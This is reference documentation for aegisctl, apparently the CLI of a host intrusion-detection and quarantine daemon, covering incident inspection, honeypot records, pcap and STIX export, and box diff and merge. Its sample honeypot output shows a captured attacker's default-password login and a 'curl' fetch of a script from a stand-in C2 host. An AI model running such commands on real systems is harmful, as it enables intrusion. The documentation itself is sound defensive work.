# aegisctl

`aegisctl` asks a running aegisd what it has seen, and checks whether a
host can run aegisd at all. Every command except `preflight`,
`incidents diff`, `incidents merge` and `incidents discard` talks to
the daemon over its control socket, which only root can use.

```text
aegisctl [--socket <path>] [--config <path>] [--json] <command>
```

## Global flags

- `--socket <path>`: the control socket. Default
  `/run/aegis-v2/aegisd.sock`.
- `--json`: print JSON instead of a table.
- `--config <path>` (from v0.4.0): aegisd's config, read only for
  `[incidents] dir`, which `incidents diff`, `merge`, `discard` and the
  box section of `incidents show` need. `merge --allow` writes to
  `10-aegisctl.toml` in the `allowlist.d` beside it. Default
  `/etc/aegis-v2/config.toml`; without one, the default directory,
  `/var/lib/aegis-v2/incidents`.
- `--help`, `--version`.

`--json` works on every command and can go before or after it.

## Exit codes

| Code | Meaning                                              |
| ---- | ---------------------------------------------------- |
| 0    | success                                              |
| 1    | an error (printed to stderr), or a preflight `FAIL`  |
| 2    | preflight only: warnings, no failures                |

A refused `incidents release` or `incidents kill` is an error too, and
so is any refusal from `incidents merge` or `incidents discard`. A
merge that ran exits 1 after printing what it did if any step failed,
turned into a conflict while it ran, or wasn't relabelled, if a path
named with `--approve` was skipped for any reason, or if its `--allow`
couldn't be written.

## `status`

```sh
aegisctl status
```

Shows the daemon's version, mode and health counters, then its probes.

```text
version                                0.4.0
mode                                   enforce
uptime                                 2h 14m
events                                 1843920
dropped events                         0
quarantine network                     honeypot
quarantine filesystem                  refuse
open incidents                         1
observing incidents                    1
running boxes                          0
honeypot down fallbacks                0
hold device list errors                0
incident write errors                  0
incidents dropped                      0
verifications skipped                  0
defer queue overflows                  0
incident repeats not recorded          0
enforce jobs dropped                   0
telemetry dropped: journald            0
telemetry dropped: otlp queue full     0
telemetry dropped: otlp export failed  0
telemetry dropped: otlp disconnected   0
telemetry dropped: webhook queue full  0
telemetry dropped: webhook failed      0

probes
  aegis_exec_check   lsm/bprm_check_security
  aegis_exec         lsm/bprm_committed_creds
  ...
```

What each row means, with its key in `--json` output:

- **version** (`version`), **mode** (`mode`), **uptime** (`uptime_s`).
- **events** (`events_total`): probe events processed.
- **dropped events** (`dropped_events`): events the kernel ring buffer
  had no room for.
- **quarantine network** (`network`, from v0.3.0): `drop` or
  `honeypot`, from [`[quarantine] network`](configuration.md#quarantine).
- **quarantine filesystem** (`filesystem`, from v0.4.0): `refuse` or
  `overlay`, from
  [`[quarantine] filesystem`](configuration.md#quarantine).
- **open incidents** (`incidents_open`): incidents loaded. Incidents
  don't close yet, so that's all of them.
- **observing incidents** (`incidents_observing`, from v0.3.0): trees
  running in [honeypot mode](honeypot.md) right now.
- **running boxes** (`incidents_boxed`, from v0.4.0): trees running in
  a box right now.
- **honeypot down fallbacks** (`honeypot_down`, from v0.3.0):
  observations ended, or never opened, because the honeypot wasn't
  listening or wasn't accepting. Each of those trees got drop
  quarantine instead.
- **hold device list errors** (`hold_device_errors`, from v0.3.0):
  times aegisd couldn't read the numbers of the devices a held tree
  may not open (macvtap, ipvtap, vhost-vdpa, vhost-scsi) from `/proc`,
  had more than 16, or couldn't hand them to the kernel. tun, kvm,
  vhost-net and vhost-vsock stay refused regardless.
- **incident write errors** (`incident_errors`): incident writes that
  failed.
- **incidents dropped** (`incident_dropped`): decisions lost to a full
  incident writer queue.
- **verifications skipped** (`verify_skipped`): execs left unverified
  because 1,024 verifications were already in flight.
- **defer queue overflows** (`deferred_overflow`): signals scored
  without waiting for verification, because the process already had 64
  waiting or 8,192 were waiting in all.
- **incident repeats not recorded** (`incident_suppressed`): decisions
  inside an open incident that weren't recorded or sent to telemetry,
  because they added nothing new. This one grows in normal use.
- **enforce jobs dropped** (`enforce_dropped`): enforcer jobs dropped
  without running: lost to a full queue, or still queued when a reload
  switched to audit mode. That includes the jobs for children a tree
  forks after it's enforced, which can only take half the queue, so a
  forking tree can't crowd out a new throttle or quarantine. A dropped
  throttle or quarantine is also logged and sent to telemetry as
  `enforcement failed: queue full, nothing was done`; dropped child
  jobs are logged once per burst.
- **telemetry dropped: ...** (`telemetry_dropped`): records each sink
  lost.
- **probes** (`probes`): each probe's name and hook.

Every counter counts from when aegisd started. Apart from `events`,
the three incident counts and `incident repeats not recorded`, anything
other than 0 means something was lost or fell back; see
[troubleshooting](troubleshooting.md#counters-in-aegisctl-status).

## `preflight`

```sh
aegisctl preflight
```

Checks the host, with or without aegisd installed. The checks, their
fixes and the exit codes are in [preflight](preflight.md). Output is in
colour on a terminal, unless `NO_COLOR` is set.

## `incidents list`

```sh
aegisctl incidents list
```

<!-- markdownlint-disable MD013 -->
```text
ID                                    VERDICT           STATE     SCORE  ROOT PID  CREATED               UPDATED
AEG-20261019-093000-0123456789abcdef  would_quarantine  -         85.0   4242      2026-10-19T09:30:00Z  2026-10-19T09:30:02Z
AEG-20261020-141500-fedcba9876543210  quarantined       released  92.5   5150      2026-10-20T14:15:00Z  2026-10-20T14:31:40Z
```
<!-- markdownlint-enable MD013 -->

`VERDICT` is history: what aegisd decided, and it never goes back down.
`STATE` (from v0.2.1) is what's in place right now:

| `STATE`       | What it means                                              |
| ------------- | ---------------------------------------------------------- |
| `throttled`   | the tree runs in its CPU- and memory-limited scope         |
| `quarantined` | the tree is in its quarantine scope, frozen                |
| `observing`   | quarantined and running in [honeypot mode](honeypot.md)    |
| `boxed`       | from v0.4.0: its copy runs in a box, and nothing ended it  |
| `held`        | kernel holds only: the move or the freeze failed           |
| `released`    | you ended it with `incidents release`                      |
| `killed`      | you ended it with `incidents kill`                         |
| `expired`     | it's from an earlier boot, so nothing of it is left        |
| `-`           | nothing was ever enforced, as in every audit-mode incident |

The second row above, then, was quarantined and later let go. One
catch with `held`: the holds live in aegisd, so an aegisd restart lifts
them and the tree runs free, while the list still says `held`. Release
or kill it before you restart. `--json` carries the same value as
`state`, or `null` for `-`.

`SCORE` is the highest score the incident reached. The list holds
incidents updated in the last 30 days; older ones are still on disk.
With nothing to show it prints `No incidents.`

## Incident ids

Every `incidents` command but `list` takes an id in the exact form
`AEG-YYYYMMDD-HHMMSS-` plus 16 lowercase hex digits. Anything else is
refused before the daemon is asked:

```text
aegisctl: AEG-1 is not an incident id (AEG-YYYYMMDD-HHMMSS- and 16 hex digits)
```

## `incidents show <id>`

```sh
aegisctl incidents show AEG-20261019-093000-0123456789abcdef
```

Prints the summary, the member processes, and the evidence:

<!-- markdownlint-disable MD013 -->
```text
id            AEG-20261019-093000-0123456789abcdef
verdict       would_quarantine
mode          audit
score         85.0 (peak 85.0)
created       2026-10-19T09:30:00Z
updated       2026-10-19T09:30:02Z
root process  pid 4242  /usr/local/bin/aegis-sim (aegis-sim) uid 0  unverified

members (1)
  4242  /usr/local/bin/aegis-sim  unverified

evidence (2)
  TIME                  SIGNAL       BASE  MOD   REASON
  2026-10-19T09:30:02Z  MemfdCreate  20.0  0.00  memfd_create
  2026-10-19T09:30:02Z  MemfdExec    65.0  0.00  exec of a memfd (/memfd:aegis-sim (deleted))
```
<!-- markdownlint-enable MD013 -->

Evidence times are converted from boot-relative timestamps. For an
incident from an earlier boot they print as `boot+<seconds>s (previous
boot)`.

From v0.3.0, an incident the honeypot observed ends with what its
sessions saw, grouped by protocol: where the tree connected, the names
it looked up, the logins it tried, the commands it ran, its HTTP
requests and headers, and the SHA-256 of every payload it sent. Each
line shows once, however many sessions repeat it, and a protocol lists
at most 20 before it counts the rest. Past 20, each kind takes a turn,
logins and payloads first, so a flood of headers can't push the
password out of sight:

```text
honeypot (3 sessions)
  dns (1 session)
    query  A c2.example -> 198.18.0.1
    dst    198.18.0.53:53
  ssh (2 sessions)
    login    root / 123456
    payload  9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08
    command  uname -a
    command  curl -s http://c2.example/x.sh
    dst      198.18.0.1:22
    and 4 more
```

aegisd files at most 4,096 sessions into one incident. Past that it
deletes them, records `honeypot_cap_reached` on the timeline once, and
`show` ends with `filing stopped at its cap; later sessions were not
kept`. Sessions it couldn't read back are counted on a line of their
own: `and 12 more sessions not read`.

An incident with no sessions, such as any drop-mode quarantine, has no
`honeypot` section at all.

From v0.4.0, an incident aegisd tried to box ends with a box section,
read straight from the kernel and the box's image rather than from
aegisd:

```text
box
  state      running
  image      14.2 MiB used of 499.6 MiB
  changes    6 paths; `aegisctl incidents diff <id>` lists them
  merge log  2 merged, 1 skipped, 1 conflict
```

`state` is the box scope's own word: `running`, `frozen` (its run
ended and aegisd froze it), or `ended` (nothing left in it). `image` is
the space used inside the box's image against the size of its
filesystem, as the filesystem reports it. It reads higher while the
box runs: XFS holds space in reserve while the image is mounted
read-write, and gives it back once the box is gone and aegisctl reads
the image read-only. `changes` counts the paths
[`incidents diff`](#incidents-diff-id) would list, and says when that
walk was cut short. It reads no file to get there, so it can't tell a
modified file from one whose bytes are the same; `diff` does that.
`merge log` adds up `box/merge.log` by path, each path counted once by
its latest line: merged by [`incidents merge`](#incidents-merge-id),
skipped, in conflict, failed, and not relabelled; `none` before the
first merge. A migration that failed
before the box existed shows `no box image`. The section is text only:
`--json` is `incident.json` as before.

With `--json`, you get `incident.json`; see
[incidents](incidents.md#incidentjson). Sessions add one key to it, a
`honeypot` array with one object per protocol: `protocol`, `sessions`,
`lines` (each a `kind` and a `value`) and `more`, the lines left out;
and `honeypot_unread`, the sessions not read, when there are any.
`show` finds an incident by id even when it's too old for `list`.

## `incidents timeline <id>`

```sh
aegisctl incidents timeline AEG-20261019-093000-0123456789abcdef
```

One line per recorded decision: time, process, the signal this decision
added, score, and tier.

```text
2026-10-19T09:30:02Z  aegis-sim (4242)  MemfdExec  85.0  quarantine
```

In enforce mode, each batch of actions gets a row too: `enforcement`,
the steps in order (a failed one marked `(failed)`), `-` where the score
goes, and the verdict after them.

```text
2026-10-19T09:30:03Z  enforcement  hold, scope, freeze, nft drop  -  quarantined
```

A timeline that reached its 10,000-line cap ends with a row saying
`timeline truncated at 10000 lines`. From v0.3.0, each filed honeypot
session gets a row (`honeypot  http to 1.2.3.4:80 (c2.example)`), and
so does the filing cap (`honeypot  filing stopped at 4096 sessions`).

With `--json`, you get the lines of `timeline.jsonl` as a JSON array;
see [incidents](incidents.md#timelinejsonl).

## `incidents pcap <id>`

From v0.3.0.

```sh
aegisctl incidents pcap AEG-20261019-093000-0123456789abcdef > inc.pcap
```

Writes every honeypot session of the incident as one pcap, packets in
time order, ready for Wireshark, tcpdump or Zeek. The packets are
rebuilt from what each side sent, with the addresses the tree meant to
reach. Raw IPv4, so there is no link layer.

It won't write to a terminal: `stdout is a terminal; redirect it to a
file (> incident.pcap)`. The pcap stops at 256 MiB, or a million
packets. Sessions go in oldest first, and once one doesn't fit, it and
every newer one are left out. A session whose pcap is damaged is left
out too, by name. Each reason gets a line on stderr:

<!-- markdownlint-disable MD013 -->
```text
aegisctl: left out of the pcap: 3 newer sessions past the 256 MiB or 1048576-record cap
```
<!-- markdownlint-enable MD013 -->

An incident with nothing to send, because it has no sessions or none
that fit, is an error, exit code 1, and nothing is written:

<!-- markdownlint-disable MD013 -->
```text
aegisctl: aegisd: nothing to export: no honeypot sessions were filed into this incident
```
<!-- markdownlint-enable MD013 -->

aegisd runs two exports at a time. A third gets
`aegisd: busy: 2 pcap exports are running; try again`.

## `incidents stix <id>`

From v0.3.0.

```sh
aegisctl incidents stix AEG-20261019-093000-0123456789abcdef > inc.json
```

Prints a [STIX 2.1](https://docs.oasis-open.org/cti/stix/v2.1/) bundle
for your threat intel platform. In it:

- an `identity` for this host;
- one `observed-data` that refers to everything below;
- for each process in the tree, a `process` with its `file` and
  `directory`;
- for each session, a `network-traffic` to an `ipv4-addr`, with the
  JA4 fingerprint as `x_aegis_ja4` when there was a TLS hello;
- a `domain-name` for every name looked up or sent as SNI, and a
  `file` with the SHA-256 of every payload;
- an `indicator` for each of those domains and payload hashes.

Export the same incident twice and you get the same bytes. The
observables (domains, addresses, files, directories, traffic) carry
the ids STIX 2.1 itself derives from their values, so the same domain
has the same id in every incident's bundle, and in any other tool's.
A `process` has nothing STIX derives an id from, so it, the
`identity`, the `observed-data` and the indicators get a UUIDv5 of the
incident id, the type and a value. Every `created` and `modified` is
the incident's own `created`. `first_observed` and `last_observed`
span the incident and all its sessions. A drop-mode incident still
exports: the host, its processes and the observation.

A bundle holds at most 20,000 objects and 12 MiB of them. Sessions past
either, or that couldn't be read, are left out, and `observed-data`
gets `"x_aegis_truncated": true`. When filing stopped at its cap,
`observed-data` also says so in `x_aegis_note`.

## `incidents diff <id>`

From v0.4.0. Root only.

```sh
sudo aegisctl incidents diff AEG-20261019-093000-0123456789abcdef
```

What a boxed tree changed, one line per path. You read it before you
decide what, if anything, to keep:

```text
KIND      TYPE     FLAGS  PATH
added     file     setid  /usr/local/bin/.u
modified  file     -      /etc/crontab
deleted   file     -      /var/log/secure
replaced  dir      -      /root/.ssh
metadata  file     -      /etc/passwd
added     symlink  -      /tmp/s
```

| `KIND`     | What the tree did                                         |
| ---------- | --------------------------------------------------------- |
| `added`    | made something where the host has nothing                 |
| `modified` | changed the bytes, or a link's target                     |
| `deleted`  | deleted it; the box hides the host's copy                 |
| `replaced` | swapped out a whole directory, or a file for another type |
| `metadata` | kept the bytes, changed the owner, mode, times or xattrs  |

`modified` is decided by the bytes, never the timestamps, so a file
put back with its old mtime still shows. A file over 64 MiB isn't
compared and always counts as modified. `TYPE` is the box's entry
(`file`, `dir`, `symlink`, `char`, `block`, `fifo`, `socket`); for a
deletion it's what the host has at that path, or `unknown` if nothing.
`FLAGS` marks the three you most want to see before anything leaves
the box: `device` (a device node), `setid` (a setuid or setgid file)
and `fcaps` (a file with capabilities).

`PATH` is the path as the tree saw it. Where the host path it maps to
is different, it follows after `->`, and a filesystem only the tree's
own mount namespace had is marked `(box only)`. Both happen only to a
tree with a mount namespace of its own, such as a service with
`PrivateTmp=`, and v0.4.0 doesn't box those, so for now the two paths
are always the same. A `\` in a name is written `\\`. A path with a
space in it, or anything else that prints as one, is shown in double
quotes, a `"` in it as `\"`, so no name can pass for that arrow or that
mark. A directory that only
holds a changed file isn't listed itself, and the files the box was
seeded with (the honeypot's CA, in honeypot mode) are left out. The
order is the same every time: grouped by mount, in the order
`mounts.json` numbers them, then by name within each, a directory
before what's in it.

`diff` doesn't ask aegisd anything, so it works while the box runs,
after you kill it, after a reboot, and with aegisd stopped. While the
box is up its image is mounted at `box/upper`, and diff reads it there.
Otherwise diff mounts `upper.img` itself: read-only, `nosuid`, `nodev`,
`noexec`, in a mount namespace of its own that goes when diff exits.
Nothing shows up in your mount table and nothing is written to the
image. If the host went down with the box running, the image's log
wasn't closed cleanly; diff reads it without replaying the log and
says so in a line after the list, since the newest changes may be
missing.

The tree that wrote the image is hostile, and diff reads it that way.
It never follows a link: a link is listed, and what it points to is
neither read nor walked. Names are escaped as in
[Text from processes](#text-from-processes). It stops at 100,000
entries, at 128 directories deep, at a path over 4,096 bytes, or once
it holds 64 MiB of paths as printed, and its last line says which. Past 4 GiB of
comparing in all, a file the same size as the host's is counted as
modified without being read, and a line says so. Entries it couldn't
read are counted on a line of their own.

A few things get a line of their own instead of a guess. A host
directory diff can't open, for any reason but its not being there (a
link, say), means nothing below it can be told apart from the host's,
so none of it is listed and the line names the directory. And
`mounts.json` naming one upper twice, or an upper in the image it
doesn't name at all, is said, never walked as if it meant something.

With `--json`:

```json
{
  "changes": [
    {
      "kind": "modified",
      "tree_path": "/etc/crontab",
      "host_path": "/etc/crontab",
      "file_type": "file",
      "size": 451,
      "device": false,
      "setid": false,
      "fcaps": false
    }
  ],
  "cut": false,
  "cut_why": [],
  "unread": 0,
  "stale": false,
  "compare_capped": false,
  "notes": []
}
```

`kind` is `added`, `modified`, `deleted`, `replaced` or `meta`.
`host_path` is `null` for a box-only path. Paths are exact: a string
when the name is UTF-8, with control characters as `\u` escapes, and
otherwise an array of its bytes. `cut`, `stale` and `compare_capped`
are the trailing lines above; `cut_why` lists `entries`, `depth`,
`path_length` or `path_bytes`; `unread` is the count of entries it
couldn't read. Each of `notes` has a `note` of `duplicate_upper` (with
`n`), `stray_upper` (with `name`) or `host_unreadable` (with
`host_path` and `error`).

`diff` refuses a bad id before it reads anything, then any user but
root: `incidents diff must run as root: it reads the box's image
itself`. An incident that was never boxed, or whose migration failed
before the box was built, gets `<id> has no box`. An image that isn't
a regular file owned by root, or that group or others can write, isn't
mounted.

## `incidents merge <id>`

From v0.4.0. Root only.

```text
aegisctl incidents merge <id> [--dry-run] [--approve <path>...] [--approve-all]
    [--allow-privileged] [--confirm <path>...] [--allow]
```

Puts the changes you approve from a dead box onto the host, and logs
each one to `box/merge.log`. [Merging and discarding a box](merge.md)
walks through it.

- `--dry-run`: print the operations, change nothing. With no approvals,
  it shows what `--approve-all` would do.
- `--approve <path>...`: merge the changes at these host paths.
- `--approve-all`: merge every change. Can't be used with `--approve`.
- `--allow-privileged`: let setuid, setgid and file capabilities
  through.
- `--confirm <path>...`: merge these approved paths although they
  conflict: the host's copy changed since the quarantine, or the box
  made one where the host now has one.
- `--allow`: also add an allowlist pin for the incident's root
  executable to `allowlist.d/10-aegisctl.toml`, and the lists for the
  signals the root process fired itself, and print the reload line.

With neither `--approve` nor `--approve-all`, and a terminal on stdin,
merge asks about each path, showing every operation on it: `y`, `n` or
`q`. Without a terminal, nothing is approved.

Each line of output is one operation, `write`, `mkdir`, `chown/chmod`,
`symlink` or `delete`, or a skip, `skip`, `conflict` or `failed`, then
the host path, escaped as `diff` escapes it, and what it brings (owner,
mode, `+acl`, size, a link's target) or why it's skipped. A real run
ends with `<n> done, <m> skipped`, `<k> not relabelled` if `restorecon`
failed anywhere, the lines of anything that failed or changed under
it, and `approved but not merged:` for each path named with `--approve`
that was skipped; then it exits 1.

It refuses, changing nothing:

- a box that's still running: `the box of <id> is still running; kill
  it first (aegisctl incidents kill <id>)`, or whose image is still
  mounted at `box/upper`;
- an image whose log wasn't replayed, or a box `diff` couldn't walk all
  of;
- with `--allow`, an executable that no longer hashes to what the box
  saw, or a box that recorded no hash.

`--json` doesn't change its output.

## `incidents discard <id>`

From v0.4.0. Root only.

```sh
sudo aegisctl incidents discard AEG-20261019-093000-0123456789abcdef --yes
```

Deletes the incident's `box/` directory, the image included, and
prints `Deleted the box of <id>, with <n> unmerged changes.` Without
`--yes` it says that first and asks; with no terminal and no `--yes`,
it refuses. "Unmerged" counts the changes `box/merge.log` doesn't
record as merged. It refuses a box that's still running, and one whose
image is still mounted at `box/upper`.

## `incidents release <id>`

From v0.2.0.

```sh
aegisctl incidents release AEG-20261019-093000-0123456789abcdef
```

Undoes what enforce mode did to an incident. A quarantined tree loses
its kernel holds while it's still frozen, then is thawed and gets its
network back; a throttled one loses its CPU and memory limits. An
observed tree is frozen first, then released the same way, with every
hold the kernel copied to its children and every honeypot rule
removed. The tree
stays in its scope, so a released quarantine's accounting remains under
`aegis-quarantine.slice`.

```text
released AEG-20261019-093000-0123456789abcdef: thawed, network restored
```

A throttle prints `released <id>: limits lifted` instead. It works from
the actions recorded on the incident, so it still works after a daemon
restart, and after you've switched `mode` back to `"audit"`.

After a reboot there's nothing left to release: the scope, the freeze
and the nftables rule went with the old boot. Release of an incident
from an earlier boot runs nothing, records it as ended, and answers
`<id> is from an earlier boot; nothing of it is left on this host`.

It refuses, with exit code 1, an incident that was never enforced
(`<id> was never enforced`) and one already released
(`<id> is already released`).

From v0.4.0 it also refuses a boxed incident, and one whose original
was killed at cutover: there's no host process left to release, so kill
it instead. Mid-migration, release stops the helper and kills the box
before it releases the original, but only while criu hasn't touched the
tree; after that it's refused until the migration ends. See
[the box](incidents.md#when-a-boxs-run-ends).

With `--json`, you get `{"done": "<the line above>"}`.

## `incidents kill <id>`

From v0.2.0.

```sh
aegisctl incidents kill AEG-20261019-093000-0123456789abcdef
```

Sends SIGKILL to a quarantined tree, frozen or not, and removes its
network rules, the honeypot's included. It prints `killed <id>`.

A throttled incident has nothing to kill: aegisctl says
`<id> was only throttled; release it instead`. Kill also refuses an
incident that was never enforced or was already released or killed.
Every refusal exits 1. Like release, kill of an incident from an
earlier boot runs nothing and records it as ended.

From v0.4.0, kill of a boxed incident kills its `-b` scope too, and once
both scopes are empty has the helper unmount the box's image, detach its
loop device and remove its veth. The image itself, `box/upper.img`,
stays. Mid-migration, kill stops the helper and kills the box before
the original. After an aegisd restart, or a reboot, kill still reaches
whatever of the box is left.

With `--json`, you get `{"done": "killed <id>"}`.

## Text from processes

Paths and process names come from whatever ran, and an attacker
controls both, as do the names in a box's image. Before printing them,
`aegisctl` turns control characters and bidirectional or zero-width
marks into visible escapes such as `\x1b` or `\u{202e}`, so a crafted
name can't rewrite your terminal. A name that isn't UTF-8 shows its
odd bytes as `\xff`. In `incidents diff`, a backslash in a name shows
as `\\`, so a name spelled `a\x1bb` can't pass for one holding a real
escape. The same goes for everything the honeypot recorded, which
the observed tree controls. JSON output, `--json` and `incidents stix`,
writes those characters as `\u` escapes, which parse back to the same
string.

## Errors

Errors go to stderr, prefixed with `aegisctl:`, with exit code 1.

- `aegisd is not running (no socket at ...)`: the daemon isn't up.
- `aegisctl must run as root`: the socket refused your user.
- `aegisd: no such incident`: no incident has that id.
- `no reply from aegisd within 30 s`: the daemon is stuck or
  overloaded.
- `aegisd: enforcer busy, try again`: release and kill (from v0.2.0)
  found the enforcer's queue full.
- ``aegisd: still queued; check `aegisctl incidents show <id>` shortly``:
  the enforcer was still busy after 25 s. Your request isn't lost. It
  runs when the enforcer gets to it, so don't send it again.
  (Before v0.2.1 this said `timed out waiting for the enforcer`.)

- `aegisd is older than this aegisctl and can't answer that; it needs
  v0.3.0 or later`: `pcap` and `stix` against an older daemon.

Replies over 16 MiB are refused rather than read.

## The protocol

For scripts that want to skip `aegisctl`: connect to the socket as
root, write one JSON request per line, read one JSON response per line.
Requests are `"Status"`, `"IncidentsList"`,
`{"IncidentShow":{"id":"<id>"}}` and
`{"IncidentTimeline":{"id":"<id>"}}`, and from v0.2.0
`{"IncidentRelease":{"id":"<id>"}}` and `{"IncidentKill":{"id":"<id>"}}`,
which answer `{"Done":"<message>"}`. From v0.3.0,
`{"IncidentStix":{"id":"<id>"}}` answers `{"Stix":<bundle>}`, and
`{"IncidentPcap":{"id":"<id>"}}` answers
`{"Pcap":{"bytes":<n>,"sessions":<n>,"left_out":<n>}}`, followed by
exactly `bytes` bytes of pcap and then the next reply. An error comes
back as `{"error":"<message>"}`.

```sh
echo '"Status"' | socat - UNIX-CONNECT:/run/aegis-v2/aegisd.sock
```

The protocol may change before 1.0; `aegisctl --json` is the more
stable interface.
